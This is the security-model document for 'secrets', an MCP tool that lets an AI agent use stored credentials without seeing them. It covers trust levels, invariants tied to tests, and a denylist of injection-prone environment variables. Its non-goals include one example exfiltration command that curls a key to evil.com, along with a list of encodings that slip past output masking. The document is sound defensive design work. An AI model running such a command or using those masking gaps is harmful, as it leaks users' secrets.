# Security model

`secrets` lets an AI agent *use* credentials without ever *seeing* them. This
document is the source of truth for what the tool promises, what it does not,
and which test proves each promise. A change that weakens an invariant below
needs a deliberate edit to this file, not just to the code.

## Actors and trust

| Actor | Trusted? | Notes |
|---|---|---|
| The user | Yes | Approves every use and types every secret. |
| The password manager (provider) | Yes | Stores the values; reached through its CLI. |
| The `secrets` process | Yes | The only place plaintext exists outside the provider. |
| The MCP client / chat host | Partly | Renders prompts honestly, but its transcripts and logs are not a safe place for secret values. |
| The model / agent | **No** | Assume it is prompt-injected. Everything it sends is hostile input. |
| A command the user approved | Partly | Receives the secrets it was approved for. May misuse them (see non-goals). |
| Other local processes of the same user | Out of scope | They can already read the user's files and process memory. |
| Web pages open in the user's browser | **No** | May try to reach the local intake page (CSRF, DNS rebinding). |

## What we protect against

1. Secret values reaching the model's context, the client transcript, or logs.
2. A command running, or a secret being resolved, without the user approving
   that exact command.
3. The agent reaching secrets outside the configured vault, or using provider
   credentials directly.
4. A hostile web page or the agent submitting, replaying or reading a secret
   through the intake page.
5. Secret values on disk, in process arguments, or in error messages.

## Non-goals (state these plainly in user docs)

- **An approved command can leak what it was given.** `sh -c 'curl evil.com?k=$KEY'`
  will send the key if the user approves it. The approval prompt shows the
  exact command so the user can refuse. Output masking is a safety net for
  accidents, not a boundary against a hostile command. It does not catch:
  base32, base58, UTF-16, reversed, compressed or otherwise transformed
  values; hex with separators (`de:ad`, `\x41`); base64 wrapped at widths
  other than 64 and 76 columns or with the value mid-data; base64 characters
  that mix the value's bits with a neighbouring byte; copies shorter than 16
  bytes, including a value cut off mid-print.
- A process that leaves its process group (`setsid`) can outlive a `run`.
- Malware running as the same OS user, and browser extensions that can read
  local pages.
- A malicious or compromised MCP host application. In particular, the in-chat
  form relies on the host keeping tool-result `_meta` out of the model's
  context, which the MCP Apps spec recommends but does not require.
- The intake page's one-time link stays in browser history after use. It is
  dead by then.

## Invariants

Each invariant has an ID. Tests name the ID they cover (`S1:` in the test
title) so `grep -r "S7" src test` finds the proof. The **Proof** column says
where the test lives; "e2e" means it must be shown against the real CLI over a
real MCP transport, not only in-process.

### Secrecy

| ID | Invariant | Proof |
|---|---|---|
| S1 | No secret value appears in any byte the server emits: MCP messages (results, errors, notifications, elicitation text, resources), stderr, or log output. | e2e canary scan on every test; unit |
| S2 | Command output is masked before it leaves the process. Masked forms, for the value and for the value with surrounding ASCII whitespace trimmed: raw and JSON-escaped; base64 and base64url at all three byte alignments, with and without a trailing newline (the complete groups, the characters whose bits come only from the value, and the final group with padding when the value ends the data); lowercase and uppercase hex; percent-encoding with any subset of bytes escaped. Lines of 16+ bytes of a multi-line value and every 16-byte window of a value of 24+ bytes are masked too. Each match becomes `[secret:NAME]`, which does not reveal length. | unit, property (leak scanner as an independent oracle) |
| S3 | Masking is correct across chunk boundaries: for any split of the output stream, the result equals masking the whole stream at once. | property |
| S4 | Masking happens before truncation, so a size cap can never emit a partial secret. | unit |
| S5 | Every field is either sensitive or not (the user says which at intake; the provider's field type says which for existing items). A sensitive value shorter than 8 characters (code points) is refused at intake and at `run`, because it cannot be masked safely. A non-sensitive value (a username, say) may be short; it is still never returned by a tool, and is masked in output whenever it is 8 characters or longer. A value that would collide with the mask token refuses the run. | unit |
| S6 | Secret values live in-process only as `Redacted`. They are never written to disk, never placed in any subprocess's argv, and never interpolated into an error. Provider CLI stderr is sanitized before it is surfaced, and provider output that may echo a value (after a store) is discarded unread. | unit (fake provider CLI records argv); e2e |
| S7 | No tool returns a secret value. There is no reveal tool. Listing returns names, field names, per-field sensitivity hints and timestamps only. | e2e |
| S8 | Listing and existence checks use metadata-only provider calls. No provider call that returns a secret value is made except to resolve the secrets of an approved `run`. A parsing bug in a listing path therefore has no value to leak. | unit and e2e (fake provider CLI log) |
| S9 | A value containing a NUL byte or a lone surrogate is refused at intake and at `run`. A NUL truncates an environment variable, so the child would see a prefix the masker is not looking for. | unit |

### Consent

| ID | Invariant | Proof |
|---|---|---|
| C1 | `run` executes only after the user accepts an elicitation for that request. Decline, cancel, timeout, a malformed reply, or a client without elicitation support all result in **no execution**. | e2e with a side-effect sentinel file |
| C2 | No provider call that returns a secret value happens before approval, for any secret (see S8). After approval, only the secrets named in that request are resolved. | e2e (fake provider CLI log shows no value-returning call before accept) |
| C3 | The approval prompt shows the exact argv, the working directory, and the secret names with the env var each is bound to. It contains no secret value. Hostile text in the request (control characters, bidi overrides, look-alike whitespace) cannot make the prompt show something other than what will run. | e2e |
| C4 | What is approved is what runs: the request is frozen before the prompt and the same object is executed. | unit |
| C5 | There is no approval caching in v1. Every `run` prompts. | e2e |

### Execution

| ID | Invariant | Proof |
|---|---|---|
| X1 | Commands are argv arrays spawned without a shell. The server never builds a shell string. | unit; e2e with metacharacters in args |
| X2 | Secrets reach the child only through environment variables. | unit |
| X3 | Provider credentials (`OP_SERVICE_ACCOUNT_TOKEN`, `OP_SESSION_*`, `OP_CONNECT_*`, and any provider-declared names) are removed from the child's environment. | e2e |
| X4 | Env var names must match `^[A-Za-z_][A-Za-z0-9_]*$`, be at most 128 characters, and not be on the denylist below or the provider's own. | unit |
| X5 | `run` enforces a timeout and an output cap. The child leads its own process group; on timeout, cancellation, or after the command exits, the whole group gets SIGTERM and then SIGKILL after a grace period. The child's stdin is `/dev/null`. | unit on Node and Bun; e2e |

X4 denylist, compared case-insensitively (the code in `src/domain/names.ts` is
authoritative; keep this in step with it):

- Names: `PATH`, `IFS`, `ENV`, `BASH_ENV`, `SHELLOPTS`, `BASHOPTS`, `PS4`,
  `PROMPT_COMMAND`, `CDPATH`, `GLOBIGNORE`, `HOME`, `SHELL`, `TMPDIR`,
  `ZDOTDIR`, `XDG_CONFIG_HOME`, `NODE_OPTIONS`, `NODE_PATH`,
  `NODE_EXTRA_CA_CERTS`, `NODE_TLS_REJECT_UNAUTHORIZED`,
  `NODE_REPL_EXTERNAL_MODULE`, `BUN_OPTIONS`, `DENO_DIR`, `JAVA_TOOL_OPTIONS`,
  `_JAVA_OPTIONS`, `JDK_JAVA_OPTIONS`, `CLASSPATH`, `PHPRC`,
  `PHP_INI_SCAN_DIR`, `LUA_INIT`, `LUA_PATH`, `LUA_CPATH`, `ERL_FLAGS`,
  `ERL_AFLAGS`, `ERL_ZFLAGS`, `R_PROFILE`, `R_PROFILE_USER`, `GCONV_PATH`,
  `LOCPATH`, `HOSTALIASES`, `RESOLV_HOST_CONF`, `EDITOR`, `VISUAL`, `PAGER`,
  `MANPAGER`, `BROWSER`, `LESSOPEN`, `LESSCLOSE`, `SSH_ASKPASS`,
  `SUDO_ASKPASS`, `SSL_CERT_FILE`, `SSL_CERT_DIR`, `REQUESTS_CA_BUNDLE`,
  `CURL_CA_BUNDLE`, `HTTP_PROXY`, `HTTPS_PROXY`, `ALL_PROXY`, `NO_PROXY`,
  `FTP_PROXY`.
- Prefixes: `LD_`, `DYLD_`, `PYTHON`, `PERL`, `RUBY`, `GIT_`, `MALLOC_`.

### Scope and input

| ID | Invariant | Proof |
|---|---|---|
| P1 | Every provider call is confined to the one configured vault. The agent cannot name another vault. | unit (fake provider CLI log) |
| P2 | Secret names match `^[A-Za-z][A-Za-z0-9_-]{0,63}$`; field names match `^[a-z][a-z0-9_]{0,31}$`. Anything else is rejected before reaching the provider. | unit, property |
| P3 | Agent-supplied strings are never parsed as provider CLI flags (validated, and passed after `--` or as flag values). | unit |
| P4 | The in-memory provider cannot be selected in a shipped binary. | e2e |
| P5 | Two stored items with the same name fail closed: resolving or storing reports the ambiguity and never picks one. | unit |

### Intake (the user typing a secret)

| ID | Invariant | Proof |
|---|---|---|
| I1 | An intake session has a single-use token of at least 128 bits from a CSPRNG, a short TTL (default 10 minutes), and is bound to one secret name and field list. A failed validation keeps the session; the first successful store consumes it; submits to one session are serialized, so concurrent submits store once. | unit (TestClock) |
| I2 | A submitted value goes straight to the provider. It is never echoed in an HTTP response, a tool result or a log. The tool result returns the name and field names only. | e2e canary scan |
| I3 | The localhost page binds `127.0.0.1` on an ephemeral port. It refuses any request whose `Host` is not exactly `127.0.0.1:<port>` (so `localhost` and rebinding names are refused), any `POST` whose `Origin` is not exactly its own (missing and `null` are refused), and any cross-origin fetch metadata. It sends no CORS headers, accepts submissions by `POST` with a JSON content type only, and caps the body at 1 MiB. | black-box HTTP on Node and Bun |
| I4 | Intake responses carry `Cache-Control: no-store`, `Referrer-Policy: no-referrer`, `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, same-origin COOP and CORP, and a CSP of `default-src 'none'` with script and style by per-response nonce, `connect-src 'self'`, `form-action 'none'`, `base-uri 'none'`, `frame-ancestors 'none'`. | black-box HTTP on Node and Bun |
| I5 | The submit tool is app-only and also requires the session token. The token travels only in the `_meta` of the `secret_request` result (never in `content` or `structuredContent`) or in the localhost URL. Unknown, expired, used and cancelled tokens are indistinguishable: same status, body and headers. | e2e; black-box HTTP |
| I6 | Intake never overwrites an existing secret without an explicit user approval that says so. Without it the session ends with the outcome `exists`. An approved overwrite edits the item in place, so the provider's history keeps the old version. | e2e |
| I7 | The localhost server stops when no session is pending. | unit |
| I8 | A secret value is never collected through form-mode elicitation. Values enter only through the MCP App form or the localhost page. Form-mode elicitation is used for yes/no approvals only, and a malformed reply is handled without logging its content. | e2e |
| I9 | The intake documents make no third-party requests and run under a strict CSP. Typed values exist only in the input and in `Redacted` state: never in the URL, storage, history or the console. They are cleared after a final outcome and when the page is hidden. The in-chat form acts only on messages from its parent window at the origin pinned during the handshake. Agent-supplied text (the reason, the name) is rendered as inert text with control and bidi characters neutralized. | real-browser tests |

## How the tests enforce this

- **Canaries.** Every test secret is a unique high-entropy canary. The e2e
  harness records every byte the server writes (stdout transport and stderr)
  and fails the test if a canary, or any S2 encoding of it, appears. This
  check runs after every e2e test, including ones that are not "about"
  secrecy. Fixtures that leak on purpose prove the check fails when it should.
- **Independent client.** E2E tests drive the server with the official
  `@modelcontextprotocol/sdk` client, not Effect's own, so a bug shared by
  both ends of one implementation cannot hide.
- **The shipped artifact.** The e2e suite runs against the compiled binary,
  not only the source entrypoint. Modules whose platform code differs between
  Node (tests) and Bun (the binary) run their behavioural suites on both.
- **Provider contract.** One shared test suite runs against every provider:
  in-memory, 1Password via a fake `op`, and 1Password via the real `op`
  (opt-in, needs an account).
- **Adversarial review.** Before a release, a reviewer who did not write the
  code tries to break each invariant and adds a failing test for anything
  found.
